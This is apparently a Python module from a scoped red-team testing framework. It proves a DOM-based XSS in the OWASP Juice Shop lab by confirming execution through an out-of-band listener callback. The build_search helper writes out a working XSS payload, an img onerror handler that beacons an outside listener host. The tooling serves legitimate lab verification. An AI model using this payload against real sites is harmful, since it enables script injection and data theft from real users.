"""Reflected XSS on Juice Shop search, proven by execution (Y-06).

Juice Shop reflects the `q` search term into the DOM (its documented DOM-based XSS). A
reflected string is NOT a finding on its own: we only keep it if the injected script actually
runs. The payload makes the browser beacon the lab listener with a unique token, and the same
OOB oracle as SSRF checks for the hit. The beacon targets the host-published listener because
the scoped browser re-sends every request from our host, not from inside the lab network.

Browser-only, so this is an integration/lab path. `build_search` is a pure helper the unit
tests cover; `run` drives the real scoped browser.
"""

from urllib.parse import quote

from red.adapters.browser import BrowserTool
from red.adapters.http import HttpTool
from red.lab import JUICE_SHOP, OOB_LISTENER
from red.net.record import FlowLog
from red.scope import ScopeGuard
from red.verify.export_gate import keep
from red.verify.oracle import Candidate, VerifiedFinding
from red.verify.oracles.oob import OobCallbackOracle, new_token

SEARCH_PATH = "/#/search"
# Juice Shop renders the reflected term client-side after the document loads, so the browser
# must dwell on the page for the injected script to run and beacon the listener.
RENDER_WAIT_MS = 3000


def build_search(base_url: str, listener: str, token: str) -> tuple[str, str]:
    """Return (search_url, payload). The payload beacons `listener` with `token` when it runs."""
    beacon = f"{listener.rstrip('/')}/xss/{token}"
    # <img onerror> runs a real JS handler when the search sink renders it (proving execution,
    # not just HTML injection) and fires reliably headless, unlike an <iframe src="javascript:">.
    # The Image() beacon avoids any CORS constraint on the callback.
    payload = f"<img src=x onerror=\"new Image().src='{beacon}'\">"
    return f"{base_url.rstrip('/')}{SEARCH_PATH}?q={quote(payload)}", payload


def _candidate(url: str) -> Candidate:
    return Candidate(
        domain="web_session",
        title="Reflected XSS in search",
        cwe_id="CWE-79",
        stride_category="Tampering",
        mitre_technique_id="T1059",
        target=url,
        severity="high",
    )


async def run(
    run_id: str, *, base_url: str = JUICE_SHOP, listener: str = OOB_LISTENER,
    guard: ScopeGuard | None = None, flows: FlowLog | None = None, token: str | None = None,
) -> VerifiedFinding | None:
    """Visit the search page with the payload, then check the listener for its execution."""
    token = token or new_token()
    search_url, payload = build_search(base_url, listener, token)
    async with BrowserTool(run_id, guard=guard, flows=flows) as browser:
        await browser.visit(search_url, wait_ms=RENDER_WAIT_MS)
    with HttpTool(run_id, guard=guard, flows=flows) as http:
        verdict, proof = OobCallbackOracle(
            http, token, listener=listener,
            requests=[{"method": "GET", "path": SEARCH_PATH, "note": f"q={payload}"}],
        ).judge()
    return keep(_candidate(search_url), verdict, proof)
